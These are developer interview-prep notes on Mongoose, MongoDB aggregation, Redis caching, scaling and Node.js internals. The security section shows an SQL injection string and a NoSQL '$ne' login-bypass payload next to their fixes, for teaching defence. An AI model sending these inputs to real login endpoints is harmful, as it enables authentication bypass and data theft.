Inserts multiple documents into a MongoDB collection through Mongoose and returns the inserted documents as an array.
```js
const users = await User.insertMany([
  {
    name: "Priti",
    age: 25
  },
  {
    name: "Rahul",
    age: 30
  }
]);

console.log(users);
// Returns  Array of inserted documents
[
  {
    _id: "...",
    name: "Priti",
    age: 25
  },
  {
    _id: "...",
    name: "Rahul",
    age: 30
  }
]
```


# Model.updateOne() vs Model.updateMany()
updateOne() updates the first document that matches the filter and returns an update result, not the updated document itself.
```js
const result = await User.updateOne(
  { name: "Priti" },
  {
    $set: {
      age: 26
    }
  }
);

console.log(result);

// Returns 
{
  acknowledged: true,
  matchedCount: 1,  // kitne documents match hue
  modifiedCount: 1  // kitne actually update hue
}
```
updateMany() updates all documents that match the filter and returns an update result.

```js
[
  { name: "Priti", age: 25 },
  { name: "Vipin", age: 25 },
  { name: "Divy", age: 30 }
]
const result = await User.updateMany(
  { age: 25 },
  {
    $set: {
      verified: true
    }
  }
);
console.log(result);
// Returns
{
  acknowledged: true,
  matchedCount: 2,
  modifiedCount: 2
}
```

# Model.findByIdAndUpdate()   VS Model.findOneAndUpdate()
findByIdAndUpdate() finds a document by its _id, updates it, and can return the document.
```js
const user = await User.findByIdAndUpdate(
  userId,
  {
    $set: {
      age: 26
    }
  },
  {
    new: true
  }
);
console.log(user);

// Return With 
{
  new: true// it returns the updated document:
}
// result 
{
  _id: "...",
  name: "Priti",
  age: 26
}

// With out new:true by default it returns the document before the update.
```

findOneAndUpdate() finds the first document matching a specified condition, updates it, and can return the document.

```js
// PUT is used to completely replace an existing resource with a new representation.
// PATCH is used to partially modify an existing resource by changing only the specified fields.

const user = await User.findOneAndUpdate(
  {
    email: "priti@gmail.com"
  },
  {
    // A partial update means modifying only specific fields of an existing document without replacing the entire document.
    $set: {// partial update
      age: 26
    }
  },
  {
    new: true
  }
);

console.log(user);
//Returns 
{
  _id: "...",
  name: "Priti",
  email: "priti@gmail.com",
  age: 26
}
```


# Model.deleteOne() VS   Model.deleteMany()
deleteOne() deletes the first document that matches the specified filter and returns a delete result. instead of returning deleted record deleteOne() and deleteMany() always return a result object (deletedCount tells whether anything was deleted),

```js
const result = await User.deleteOne({
  email: "priti@gmail.com"
});
// return result 
{
  acknowledged: true,
  deletedCount: 1
}
``` 

deleteMany() deletes all documents that match the specified filter and returns a delete result. instead of returning deleted records 

```js
const result = await User.deleteMany({
  age: 25
});
// Returns 
{
  acknowledged: true,
  deletedCount: 3
}
```

# Model.findByIdAndDelete()    VS Model.findOneAndDelete()
findByIdAndDelete() finds a document by its _id, deletes it, and returns the deleted document. or null if  no match found

```js
const user = await User.findByIdAndDelete(userId);
// Returns 
{
  _id: "...",
  name: "Priti",
  age: 25
}
```
findOneAndDelete() finds the first document matching the specified filter, deletes it, and returns the deleted document. or null if no match found

```js
const user = await User.findOneAndDelete({
  email: "priti@gmail.com"
});

// Returns
{
  _id: "...",
  name: "Priti",
  email: "priti@gmail.com",
  age: 25
}
```


deleteOne() and deleteMany() always return a result object (deletedCount tells whether anything was deleted), whereas findByIdAndDelete() and findOneAndDelete() return the deleted document, or null if no matching document exists.

# What is Projection?
Projection is used to include only the required fields or exclude unnecessary fields from MongoDB query results. It improves data security, reduces response size, and can improve query efficiency.
**USEFULL**
1. 🔐 Sensitive data hide
2. 📦 Reduce Response size
3. ⚡ Performance improve
4. 🧹 Clean API response
```js
{
  name: "Priti",
  email: "priti@gmail.com",
  age: 25,
  password: "123456",
  city: "Delhi"
}
// Need Only name and  email
const users = await User.find()
  .select("name email");
  //Returns
  {
  name: "Priti",
  email: "priti@gmail.com"
}
// Password exclude
const users = await User.find()
  .select("-password");// excluded password 

                                                                  1 → Include ✅
                                                                  0 → Exclude ❌

User.find(
  { email: "priti@gmail.com" }, // Filter query 
  { name: 1, email: 1 }         // Projection (include)
);

User.find(
  { email: "priti@gmail.com" },
  { password: 0 }               // Projection (exclude)
);
// ⚠️ You can't mix 1 and 0 in one projection (except _id: 0) → error
```


# What is Aggregation in mongoDB
MongoDB Aggregation is a data processing framework that transforms documents through a sequence of pipeline stages such as $match, $group, $sort, $project, and $lookup to produce a computed result.

```js
// Order collection 

{
  _id: 1,
  userId: 101,
  productId: 501,
  quantity: 2,
  price: 500,
  status: "completed"
}
//User collection
{
  _id: 101,
  name: "Priti",
  city: "Delhi"
}

const result = await Order.aggregate([
  // 1. $match
  // Sirf completed orders lenge

  {
    $match: {
      status: "completed"
    }
  },
  // 2. $lookup
  // orders ko users collection ke saath join karenge
  {
    $lookup: {
      from: "users",
      localField: "userId",
      foreignField: "_id",
      as: "user"
    }
  },
  // 3. $unwind
  // user array ko object mein convert karega
  {
    $unwind: "$user"
  },
  // 4. $group
  // City ke according orders group karenge

  {
    $group: {
      _id: "$user.city",

      totalOrders: {
        $sum: 1
      },

      totalRevenue: {
        $sum: {
          $multiply: [
            "$quantity",
            "$price"
          ]
        }
      }
    }
  },
  // 5. $project
  // Final output ka structure define karenge

  {
    $project: {
      _id: 0,

      city: "$_id",

      totalOrders: 1,

      totalRevenue: 1
    }
  },
  // 6. $sort
  // Highest revenue first

  {
    $sort: {
      totalRevenue: -1
    }
  },
  // 7. $skip
  // First result skip

  {
    $skip: 0
  },

  // 8. $limit
  // Sirf top 10 cities
  {
    $limit: 10
  }
]);

console.log(result);
```



# $lookup in mongodb
$lookup is a MongoDB aggregation stage used to combine documents from one collection with related documents from another collection, similar to a JOIN in SQL.

```$lookup performs a left outer join between two MongoDB collections by matching a field from the current collection with a field from another collection.```

```js
{
  $lookup: {
    from: "users",          // jis collection se data lana hai
    localField: "userId",   // current collection ka field
    foreignField: "_id",    // other collection ka matching field
    as: "user"              // result kis field mein aayega
  }
}

// Order collection
{
  _id: 1,
  userId: 101,
  product: "Laptop"
}
// User collection
{
  _id: 101,
  name: "Priti",
  email: "priti@gmail.com"
}
// $lookup code
const result = await Order.aggregate([
  {
    $lookup: {
      from: "users",
      localField: "userId",
      foreignField: "_id",
      as: "user"
    }
  }
]);

// Result 
{
  _id: 1,
  userId: 101,
  product: "Laptop",

  user: [
    {
      _id: 101,
      name: "Priti",
      email: "priti@gmail.com"
    }
  ]
}
```


# What is Connection pooling  ?
Connection pooling is a mechanism that maintains a set of reusable database connections and assigns them to requests as needed, reducing the overhead of repeatedly creating and closing connections.



# What does Database connection pool do?
Database connection pooling is important because it reuses a limited number of database connections, reducing connection-creation overhead, improving performance, controlling database resources, and allowing applications to handle concurrent requests efficiently.

1. 🚀 Performance improve
2. ♻️ Connection reuse
3. 📈 handle  High traffic
4. 🧠 Database resources save
5. ⚡ Connection creation  overhead  Reduce

```js
// Connection Pool = Create once → Reuse many times → Better performance + scalability
mongoose.connect(MONGO_URI, {
  maxPoolSize: 10
});
```

# What is  Transaction?
A transaction is a group of database operations that are treated as one unit of work. Either all operations succeed, or all of them are rolled back if any operation fails.

```js
Transaction START
       ↓
Deduct ₹500
       ↓
Add ₹500
       ↓
Both successful?
   ↓            ↓
  YES        NO
   ↓            ↓
COMMIT   ROLLBACK
   ↓            ↓
Save         Undo changes


COMMIT vs ROLLBACK
COMMIT-->> All operations successful → changes permanently save.
ROLLBACK--->> Any operation fails → transaction ke changes undo.

```
```js
// Mongoose transaction (requires a replica set or sharded cluster — not a standalone mongod)
const session = await mongoose.startSession();
try {
  session.startTransaction();

  await Account.updateOne({ _id: fromId }, { $inc: { balance: -500 } }, { session });
  await Account.updateOne({ _id: toId },   { $inc: { balance:  500 } }, { session });

  await session.commitTransaction();   // ✅ both saved
} catch (err) {
  await session.abortTransaction();    // ❌ both undone
  throw err;
} finally {
  await session.endSession();
}

// Shortcut: session.withTransaction(async () => { ... }) handles commit/abort/retry for you
```
# What is Helmet ?
Helmet is an Express.js middleware that improves application security by setting HTTP response headers that protect against common web vulnerabilities.
```js
npm install helmet
const express = require("express");
const helmet = require("helmet");
const app = express();
app.use(helmet());
app.get("/", (req, res) => {
  res.send("Hello");
});
app.listen(3000);
```

# What is sharding ? 
Sharding is a horizontal scaling technique in which data is distributed across multiple MongoDB servers (shards) using a shard key instead of storing all data on a single server.

Without Sharding
```js
                          MongoDB Server
                              ↓
                      ┌─────────────────┐
                      │   1 TB Data                  
                      │   10M Users                
                      └─────────────────┘
```
With Sharding

```js
Suppose users collection have 30 million users
Shard 1 → User 1 - 10 million
Shard 2 → User 10 - 20 million
Shard 3 → User 20 - 30 million

                                               MongoDB
                                                   ↓
                                ┌──────────────────┐────────────────┐
                                ↓                  ↓                 ↓
                            Shard 1           Shard 2            Shard 3
                                ↓                 ↓                  ↓
                            Users              Users                Users
                            1-10M              10-20M              20-30M
                    Data multiple servers par distribute ho jata hai.
```

# What is shard key?
Shard key is the field or combination of fields MongoDB uses to distribute documents across shards.

```js
{
  userId: 101,//userId shard key
  name: "Priti"
}

Sharding = Data split across servers
Replication = Data copied across servers  (Replication = Same data ki multiple copies, multiple servers par.)
```

# Replication
Replication is the process of maintaining copies of the same data on multiple MongoDB servers to provide high availability, fault tolerance, and redundancy.

```js
                               MongoDB Replica Set
                                         │
                            ┌────────────┘──────────┐
                            ↓                       ↓
                        Primary                 Secondary
                            │                      │
                          Read/Write             Copy
                            │                      │
                            └──────────────────────┘
                                        ↓
                                   Secondary
                                        │
                                      Copy
```
Primary is the MongoDB replica-set member that normally receives all write operations.

Secondary is a replica-set member that maintains a copy of the Primary's data and can become Primary if the current Primary fails.

# What is Horizontal scaling?
Horizontal scaling means adding more servers/instances to handle increased traffic.
```js
 Client
    ↓
Server 1
// After
                                Client
                                  │
                                  ▼
                        NGINX/Reverse proxy
                          Load Balancer
                                  │
                      ┌───────────┼───────────┐
                      ▼           ▼           ▼
                   Node 1       Node 2       Node 3
                   :3001        :3002         :3003
```

# What is Vertical scaling?
Vertical scaling means increasing the CPU, RAM, storage, or other resources of an existing server.
```js
                  Before                After
                ┌─────────┐        ┌─────────────┐
                │ Server      →      Server             
                │ 4 CPU               16 CPU              
                │ 8 GB                32 GB RAM        
                └─────────┘        └─────────────┘
```

# What is  Caching ?
Caching is a technique of temporarily storing frequently accessed data in a fast storage layer so that future requests can retrieve it faster instead of fetching it again from the original source.
⚡ Response time improves
🗄️ Database load reduce 
📈 High traffic handle
💰 Database resources bachane 

**cache aside pattern**
Cache-aside pattern is a caching strategy where the application first checks the cache for data. If the data is found, it returns it; if not, it fetches the data from the database, stores it in the cache, and then returns it.

Without caching
Client
  ↓
Node.js
  ↓
MongoDB
  ↓
Data
  ↓
Node.js
  ↓
Client
```js
// With caching 
                      Client
                        ↓
                      Node.js
                        ↓
                      Redis Cache
                        │
                        ├── Data found? → Return immediately ⚡
                        │
                        └── Not found?
                                ↓
                            MongoDB
                                ↓
                            Data (stores )
                                ↓
                            Redis
                                ↓
                            Client
            
            
const products = await Product.find();

First request:
Client
 ↓
Redis ❌
 ↓
MongoDB
 ↓
Products
 ↓
Redis ✅
 ↓
Client


Next request:
Client
 ↓
Redis ✅
 ↓
Products ⚡
```

# Cache Hit vs Cache Miss
A cache hit occurs when the requested data is already available in the cache, so the application can return the data directly from the cache without accessing the original data source.
```js
            Client
              ↓
            Cache
              ↓
            Data found ✅
              ↓
            Return data
        
const data = await redis.get("users");

if (data) {
  return JSON.parse(data); // Cache Hit
}
```
A cache miss occurs when the requested data is not available in the cache, so the application must fetch it from the original data source, such as a database, and may store it in the cache for future requests.

```js
              Client
                ↓
              Cache
                ↓
              Data not found ❌
                ↓
              MongoDB
                ↓
              Get data
                ↓
              Store in Cache
                ↓
              Return data
```
```js
const cachedData = await redis.get("users");
if (!cachedData) {
  const users = await User.find();
  await redis.set(
    "users",
    JSON.stringify(users)
  );
  return users; // Cache Miss
}
```

# What is Redis kya hai?
Redis (Remote Dictionary Server) is an in-memory key-value data store that keeps data in RAM, making it extremely fast. (It can optionally persist to disk using RDB snapshots or AOF logs, but it is primarily memory-based.) It is mainly used to cache frequently used data and reduce the load on the main database, which improves system performance and response time.

Stores frequently accessed data so applications can retrieve it quickly without querying the main database, improving performance and response time.
Used to store user sessions for fast authentication and helps manage queues, leaderboards, and analytics in applications requiring quick updates.
```js
const cachedProducts = await redis.get("products");

if (cachedProducts) {
  return JSON.parse(cachedProducts);
}
const products = await Product.find();
await redis.set(
  "products",
  JSON.stringify(products),
  { EX: 60 }
);

return products;
```

```js
                             Client
                                ↓
                              Nginx
                                ↓
                          Load Balancer
                                ↓
              ┌──────────────────────────────────────┐
              ↓                                      ↓
          Node Server 1                         Node Server 2
              │                                       │
              └───────────────────────────────────────┘
                                ↓
                             Redis
                                 │
                       ┌─────────┼─────────┐
                       ↓         ↓         ↓                 
                     Cache             Session   Queue
                                 ↓
                           MongoDB
```

# What is  Cache invalidation ?
Cache invalidation is the process of removing, updating, or marking cached data as stale when the original data changes, so users don't receive outdated information.
```js
{
  name:"Laptop",
  price:50000
}
In mongodb price: 50000 → 45000

In Redis price: 50000 

                          Update MongoDB
                              ↓
                          Price = 45000
                              ↓
                          Invalidate Redis
                              ↓
                          Delete old cache
                              ↓
                          Next request
                              ↓
                          Cache MISS
                              ↓
                          MongoDB
                              ↓
                          45000
                              ↓
                          Store new value in Redis
      
Database changes
      ↓
Cache has old data
      ↓
Invalidate
      ↓
Remove / Update cache
      ↓
Fresh data ✅
```
```js
await Product.findByIdAndUpdate(
  productId,
  { price: 45000 }
);
// Old cached value remove
await redis.del(`product:${productId}`);

// Next request:
const cached = await redis.get(`product:${productId}`);

if (cached) {
  return JSON.parse(cached);
}

// Cache miss
const product = await Product.findById(productId);

await redis.set(
  `product:${productId}`,
  JSON.stringify(product),
  { EX: 60 }
);

return product;


//TTL - Cache automatically expire:
await redis.set(
  "product:101",
  JSON.stringify(product),
  { EX: 60 } //  Cache automatically expire:  After 60 seconds  cache expire 
);
```

# What is TTL ?
TTL (Time To Live) defines how long a piece of data remains valid or stored before it automatically expires.
```js
await redis.set(
  "product:101",
  JSON.stringify(product),
  {
    EX: 60
  }
);
```

# Why do we use Redis in Node.js?
Redis is used with Node.js as a high-speed in-memory data store to reduce database load, improve response time, manage sessions, implement rate limiting, and process background jobs through queues.
1. ⚡ Faster response
2. 🗄️Reduce  Database load
3. 🔄 Cache Hit / Miss
4. 🔐 Session management
5. 🚦 Rate limiting
6. 📩 Background jobs / queues




# Load Balancer
A load balancer distributes incoming requests across multiple servers to prevent overload and improve scalability, performance, and availability.
Users
  ↓
Node.js Server

```js
                                Client
                                  │
                                  ▼
                              NGINX
                          Load Balancer
                                  │
          ┌───────────────────────┼─────────────────────┐
          ▼                      ▼                      ▼
       Node 1              Node 2                  Node 3
       :3001                :3002                    :3003

// 1000
        1000 Requests
               ↓
        Load Balancer
          ↙   ↓   ↘
        300   350   350
        ↓     ↓     ↓
        S1    S2    S3 
```
Scalability → multiple servers use kar sakte hain.
High availability → ek server fail ho jaye to traffic dusre servers par ja sakta hai.
Performance → workload distribute hota hai.
Fault tolerance → unhealthy servers ko traffic se remove kiya ja sakta hai.

# Rate Limiting
Rate limiting is a mechanism that controls how many requests a client can make to a server or API within a defined time window, helping prevent abuse, brute-force attacks, and excessive server load.

```js
const express = require("express");
const rateLimit = require("express-rate-limit");
const app = express();
app.use(express.json());

// 1. Login Rate Limiter

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes

  max: 5, // Maximum 5 requests per IP

  message: {
    success: false,
    message: "Too many login attempts. Please try again later."
  },

  standardHeaders: true,
  legacyHeaders: false
});
// 2. Login API
app.post(
  "/api/auth/login",
  loginLimiter,
  async (req, res) => {
    const { email, password } = req.body;
    console.log("Login attempt:", email);

    // Normally:
    //
    // 1. User database se find hoga
    // 2. Password bcrypt se compare hoga
    // 3. JWT generate hoga

    res.json({
      success: true,
      message: "Login request received"
    });
  }
);
app.listen(3000, () => {
  console.log("Server running on port 3000");
});
```
```js
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 5
});

const otpLimiter = rateLimit({
  windowMs: 10 * 60 * 1000,
  max: 3
});

const apiLimiter = rateLimit({
  windowMs: 60 * 1000,
  max: 100
});

app.post(
  "/api/auth/login",
  loginLimiter,
  loginController
);

app.post(
  "/api/auth/send-otp",
  otpLimiter,
  sendOtpController
);

app.use(
  "/api",
  apiLimiter
);
```
In a production Express application, I would apply stricter rate limits to sensitive endpoints such as login, OTP, and password-reset APIs. For a single instance, an in-memory limiter can work, while a distributed deployment with multiple Node.js instances should use a shared store such as Redis so that all instances enforce the same limit.

 # What is  Nginx + Node.js  architecture?
Client → Nginx → Node.js
Nginx is a high-performance web server and reverse proxy that forwards client requests to backend servers.

Nginx is a high-performance web server and reverse proxy commonly used to serve static content, route requests to backend servers, load-balance traffic, handle HTTPS, and improve application performance and availability.

# What is Reverse Proxy?
A reverse proxy is a server that sits between clients and backend servers and forwards client requests to the appropriate backend server.
Client
  ↓
Reverse Proxy = Gatekeeper 🚪
  ↓
Backend Server



# Redis vs MongoDB?
MongoDB is primarily a persistent NoSQL document database, while Redis is primarily an in-memory data store commonly used for caching, sessions, queues, and fast temporary data.
```js
// Mongodb  stores data like this (persistent)
{
  _id: 101,
  name: "Laptop",
  price: 50000,
  stock: 20
}

// Redis stores data   (key → value, for fast access)
product:101
    ↓
{
  name: "Laptop",
  price: 50000
}
TTL: 60 seconds
```

# What is Session storage using Redis?
Session storage using Redis means storing a user's session data in Redis instead of keeping it inside the Node.js server's memory.
```js
app.use(session({
  store: new RedisStore({
    client: redisClient
  }),
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,
    maxAge: 1000 * 60 * 60
  }
}));
```


# Distributed caching kya hai?
Distributed caching means the cache lives in a **shared, separate store** (like Redis) that all application instances use, instead of each Node.js server keeping its own in-memory cache.
```js
// ❌ In-memory cache per server — each instance has different/stale data
const cache = new Map();

// ✅ Distributed cache — Node 1, Node 2, Node 3 all read/write the same Redis
await redis.set("user:101", JSON.stringify(user), { EX: 60 });
```
Benefits: consistent data across instances, cache survives app restarts, scales independently.

# Brute-force attack?
A brute-force attack is when an attacker repeatedly tries many passwords (or OTPs/tokens) until one works.

Prevention: rate limiting on login/OTP routes (express-rate-limit + Redis), account lockout or increasing delay after failed attempts, CAPTCHA after several failures, strong password rules, slow password hashing (bcrypt), and 2FA.

# SQL Injection?
SQL Injection happens when user input is concatenated directly into a SQL query, letting the attacker change the query itself.
```js
// ❌ Vulnerable
const q = `SELECT * FROM users WHERE email = '${req.body.email}'`;
// input: ' OR '1'='1   → returns ALL users

// ✅ Parameterized query
db.query("SELECT * FROM users WHERE email = ?", [req.body.email]);
```

# NoSQL Injection?
NoSQL Injection happens when attacker-controlled objects (often MongoDB operators like `$ne`, `$gt`, `$where`) are passed straight into a query.
```js
// body: { "email": "admin@x.com", "password": { "$ne": null } }
await User.findOne({ email: req.body.email, password: req.body.password }); // ❌ matches any password!

// ✅ Prevention
// - validate types/shape (Joi / Zod / express-validator): password must be a string
// - use mongoose with strictQuery / sanitizeFilter, or express-mongo-sanitize to strip $ and . keys
// - never compare plain passwords in the query — fetch by email, then bcrypt.compare()
```

# TLS ka basic working?
TLS (Transport Layer Security) encrypts data between client and server (it's the "S" in HTTPS).
```text
1. Client Hello   → supported TLS versions + cipher suites + random
2. Server Hello   → chosen cipher + server certificate (public key)
3. Client verifies the certificate is signed by a trusted CA and matches the domain
4. Key exchange (e.g. ECDHE) → both sides derive the same symmetric session key
5. All further data is encrypted with that fast symmetric key
```
It provides **encryption** (no eavesdropping), **authentication** (you're talking to the real server) and **integrity** (data can't be modified in transit).

# Secrets/environment variables safely kaise manage karoge?
- Keep secrets (DB URI, JWT secret, API keys) in environment variables, not in code: `process.env.JWT_SECRET`.
- Use a `.env` file only for local development (load with `dotenv`) and add `.env` to `.gitignore`; commit a `.env.example` with dummy values.
- In production, use the platform's secret manager (AWS Secrets Manager / SSM, Azure Key Vault, GCP Secret Manager, Vercel/Render env settings, Kubernetes Secrets).
- Validate required env vars at startup and fail fast if missing.
- Rotate secrets periodically and immediately if leaked; never log them.

# API security ke best practices?
- HTTPS everywhere (TLS)
- Strong authentication (JWT / sessions) + authorization checks on every protected route (RBAC / permissions)
- Input validation & sanitization (Joi / Zod) → prevents injection
- Rate limiting & brute-force protection
- Security headers with Helmet; strict CORS (only known origins)
- Hash passwords with bcrypt; store tokens in HttpOnly, Secure, SameSite cookies
- Don't leak internal errors/stack traces to clients; centralized error handler
- Least-privilege DB users; keep dependencies updated (`npm audit`)
- Logging & monitoring of suspicious activity






## Advanced Node.js & Production

# What are the Event Loop phases in Node.js?
The Node.js event loop (provided by libuv) runs in phases. Each phase has its own queue of callbacks:

```text
   ┌──────────────────────────┐
┌─>│         timers           │  setTimeout / setInterval callbacks
│  └────────────┬─────────────┘
│  ┌────────────┴─────────────┐
│  │     pending callbacks    │  some system I/O callbacks (e.g. TCP errors)
│  └────────────┬─────────────┘
│  ┌────────────┴─────────────┐
│  │       idle, prepare      │  internal use
│  └────────────┬─────────────┘
│  ┌────────────┴─────────────┐
│  │           poll           │  retrieve new I/O events, run I/O callbacks
│  └────────────┬─────────────┘
│  ┌────────────┴─────────────┐
│  │           check          │  setImmediate callbacks
│  └────────────┬─────────────┘
│  ┌────────────┴─────────────┐
└──┤      close callbacks     │  socket.on("close")
   └──────────────────────────┘

Between every callback: process.nextTick queue → then Promise microtask queue
```

# process.nextTick() vs setImmediate() vs setTimeout()?
- **process.nextTick()** runs right after the current operation, before Promise microtasks and before the event loop continues. Highest priority.
- **Promise.then()** (microtask) runs after the nextTick queue is empty.
- **setTimeout(fn, 0)** runs in the **timers** phase (minimum ~1ms delay).
- **setImmediate()** runs in the **check** phase, right after the poll (I/O) phase.

```js
console.log("1: sync");

setTimeout(() => console.log("5/6: setTimeout"), 0);
setImmediate(() => console.log("5/6: setImmediate"));

Promise.resolve().then(() => console.log("4: promise"));
process.nextTick(() => console.log("3: nextTick"));

console.log("2: sync");

// 1: sync
// 2: sync
// 3: nextTick
// 4: promise
// setTimeout vs setImmediate order is NOT guaranteed in the main module
// (depends on process timing) — but inside an I/O callback, setImmediate ALWAYS runs first:

const fs = require("fs");
fs.readFile(__filename, () => {
  setTimeout(() => console.log("timeout"), 0);
  setImmediate(() => console.log("immediate"));
});
// immediate
// timeout
```
⚠️ Recursive process.nextTick() can starve the event loop (I/O never runs).

# What is the libuv thread pool?
libuv keeps a pool of worker threads (default **4**, configurable with `UV_THREADPOOL_SIZE`, max 1024) for operations the OS can't do asynchronously:
- File system (`fs`) operations
- DNS lookup (`dns.lookup`)
- Crypto (`crypto.pbkdf2`, `scrypt`, `randomBytes`)
- Compression (`zlib`)

Network I/O (HTTP, TCP sockets) does **not** use the thread pool — it uses OS async mechanisms (epoll / kqueue / IOCP).

```js
// 5 pbkdf2 calls with 4 threads → first 4 finish together, the 5th takes about twice as long
process.env.UV_THREADPOOL_SIZE = 8; // must be set before the pool is first used
```

# worker_threads vs child_process vs cluster?
| | worker_threads | child_process | cluster |
|---|---|---|---|
| What | Threads inside the same process | Separate OS process | Multiple Node processes sharing one port |
| Memory | Separate V8 heap, can share memory (SharedArrayBuffer) | Fully separate | Fully separate |
| Use for | CPU-heavy JS (image processing, parsing, hashing) | Running other programs/scripts (ffmpeg, python, shell) | Using all CPU cores for an HTTP server |
| Communication | postMessage | IPC / stdin/stdout | IPC (master ↔ workers) |

```js
// worker_threads — move CPU work off the main thread
const { Worker } = require("worker_threads");

app.get("/heavy", (req, res) => {
  const worker = new Worker("./heavy-task.js", { workerData: { n: 1e9 } });
  worker.on("message", (result) => res.json({ result }));
  worker.on("error", (err) => res.status(500).json({ error: err.message }));
});

// heavy-task.js
const { parentPort, workerData } = require("worker_threads");
let sum = 0;
for (let i = 0; i < workerData.n; i++) sum += i;
parentPort.postMessage(sum);
```

# What is the cluster module?
The cluster module lets you run multiple Node.js processes (one per CPU core) that share the same server port, so a single machine can use all its cores.

```js
const cluster = require("cluster");
const os = require("os");
const express = require("express");

if (cluster.isPrimary) {
  const cpus = os.cpus().length;
  for (let i = 0; i < cpus; i++) cluster.fork();

  cluster.on("exit", (worker) => {
    console.log(`Worker ${worker.process.pid} died, restarting...`);
    cluster.fork();
  });
} else {
  const app = express();
  app.get("/", (req, res) => res.send(`Handled by ${process.pid}`));
  app.listen(3000);
}
```
In production this is usually done with **PM2 cluster mode**: `pm2 start server.js -i max`.
Because each worker has its own memory, shared state (sessions, cache, rate limits) must live in Redis/DB.

# What is backpressure in streams, and what does pipe() do?
Backpressure happens when a readable stream produces data faster than the writable stream can consume it. If ignored, data piles up in memory.

`pipe()` (and the safer `stream.pipeline()`) handle backpressure automatically: when `write()` returns false, the readable is paused until the writable emits `drain`.

```js
const fs = require("fs");
const zlib = require("zlib");
const { pipeline } = require("stream/promises");

// Compress a large file without loading it into memory
await pipeline(
  fs.createReadStream("big.log"),
  zlib.createGzip(),          // Transform stream
  fs.createWriteStream("big.log.gz")
);
// pipeline also destroys all streams and forwards errors if any step fails

// Stream a file as an HTTP response
app.get("/video", (req, res) => {
  fs.createReadStream("movie.mp4").pipe(res);
});
```

# fs sync vs async (callback) vs promises?
```js
const fs = require("fs");
const fsp = require("fs/promises");

// 1. Sync — BLOCKS the event loop (ok for startup scripts/config, never inside request handlers)
const data1 = fs.readFileSync("a.txt", "utf8");

// 2. Callback — non-blocking
fs.readFile("a.txt", "utf8", (err, data) => { /* ... */ });

// 3. Promise — non-blocking, works with async/await (preferred in modern code)
const data3 = await fsp.readFile("a.txt", "utf8");
```

# What is util.promisify()?
It converts a Node-style callback function `(err, result) => {}` into a function that returns a Promise.
```js
const util = require("util");
const fs = require("fs");

const readFile = util.promisify(fs.readFile);
const text = await readFile("a.txt", "utf8");
```

# How do you use environment variables with dotenv?
```js
// .env   (add to .gitignore!)
PORT=3000
MONGO_URI=mongodb://127.0.0.1:27017/app
JWT_SECRET=super-secret

// server.js
require("dotenv").config();          // loads .env into process.env
const port = process.env.PORT || 3000;

// Node 20.6+ can also load it natively:
// node --env-file=.env server.js
```
Note: every value in process.env is a **string** (`process.env.PORT === "3000"`).

# res.send() vs res.json() vs res.end()?
- **res.send(body)** — sends a string, Buffer, or object (objects are sent as JSON); sets Content-Type automatically.
- **res.json(obj)** — always sends JSON, sets `Content-Type: application/json`, converts `null`/`undefined` properly.
- **res.end()** — ends the response with no extra processing (from Node's http module); used for empty responses like `res.status(204).end()`.

Only one response can be sent per request — calling a second one throws `Error [ERR_HTTP_HEADERS_SENT]: Cannot set headers after they are sent to the client`. Use `return res.json(...)` to stop execution.

# Common HTTP status codes?
| Code | Meaning | Typical use |
|---|---|---|
| 200 | OK | Successful GET/PUT/PATCH |
| 201 | Created | Successful POST that created a resource |
| 204 | No Content | Successful DELETE with no body |
| 301 / 302 | Redirect | Moved permanently / temporarily |
| 304 | Not Modified | Cached response is still valid |
| 400 | Bad Request | Validation failed / malformed input |
| 401 | Unauthorized | Not logged in / invalid token |
| 403 | Forbidden | Logged in but not allowed |
| 404 | Not Found | Resource/route doesn't exist |
| 409 | Conflict | Duplicate email, version conflict |
| 422 | Unprocessable Entity | Semantically invalid data |
| 429 | Too Many Requests | Rate limit exceeded |
| 500 | Internal Server Error | Unexpected server bug |
| 502 / 503 / 504 | Bad Gateway / Unavailable / Timeout | Upstream or overload problems |

# What is an idempotent HTTP method?
An idempotent method gives the same server state no matter how many times the same request is repeated.
- **Idempotent:** GET, PUT, DELETE, HEAD, OPTIONS
- **Not idempotent:** POST (each call can create a new resource), PATCH (can be, but not guaranteed — e.g. `{ $inc: { count: 1 } }`)

Safe methods (GET, HEAD) don't change state at all. For payments, clients often send an **Idempotency-Key** header so a retried POST isn't processed twice.

# How do you implement pagination in a Node.js API?
```js
// GET /products?page=2&limit=10
app.get("/products", async (req, res) => {
  const page = Math.max(parseInt(req.query.page) || 1, 1);
  const limit = Math.min(parseInt(req.query.limit) || 10, 100); // cap the limit
  const skip = (page - 1) * limit;

  const [items, total] = await Promise.all([
    Product.find().sort({ createdAt: -1 }).skip(skip).limit(limit).lean(),
    Product.countDocuments()
  ]);

  res.json({ page, limit, total, totalPages: Math.ceil(total / limit), items });
});
```
For very large collections, **cursor-based pagination** (`find({ _id: { $lt: lastId } }).limit(10)`) is faster than skip, because skip still walks over the skipped documents.

# How do you handle file uploads in Express (multer)?
```js
const multer = require("multer");

const upload = multer({
  dest: "uploads/",
  limits: { fileSize: 2 * 1024 * 1024 },               // 2 MB
  fileFilter: (req, file, cb) => {
    if (!file.mimetype.startsWith("image/")) return cb(new Error("Only images allowed"));
    cb(null, true);
  }
});

app.post("/avatar", upload.single("avatar"), (req, res) => {
  console.log(req.file);  // { originalname, mimetype, size, path, ... }
  console.log(req.body);  // other text fields
  res.json({ message: "Uploaded" });
});
```
In production, files are usually streamed to cloud storage (S3, Cloudinary) instead of the server's disk.

# Session-based auth vs JWT auth?
| | Session (cookie + server store) | JWT |
|---|---|---|
| Where state lives | Server (Redis/DB), cookie holds only a session ID | Inside the signed token (client side) |
| Stateless? | No | Yes |
| Logout / revoke | Easy — delete the session | Hard — token valid until expiry (needs blacklist or short expiry + refresh token) |
| Scaling | Needs a shared session store (Redis) | Any server can verify with the secret/public key |
| Size | Small cookie | Larger token sent on every request |
| Good for | Traditional web apps, same domain | APIs, mobile apps, microservices |

# What are Mongoose middleware (hooks)?
Hooks are functions that run before (`pre`) or after (`post`) certain operations such as `save`, `validate`, `findOneAndUpdate`, `deleteOne`.
```js
userSchema.pre("save", async function (next) {
  if (!this.isModified("password")) return next(); // only hash when password changed
  this.password = await bcrypt.hash(this.password, 10);
  next();
});

userSchema.post("save", function (doc) {
  console.log("User saved:", doc._id);
});
```
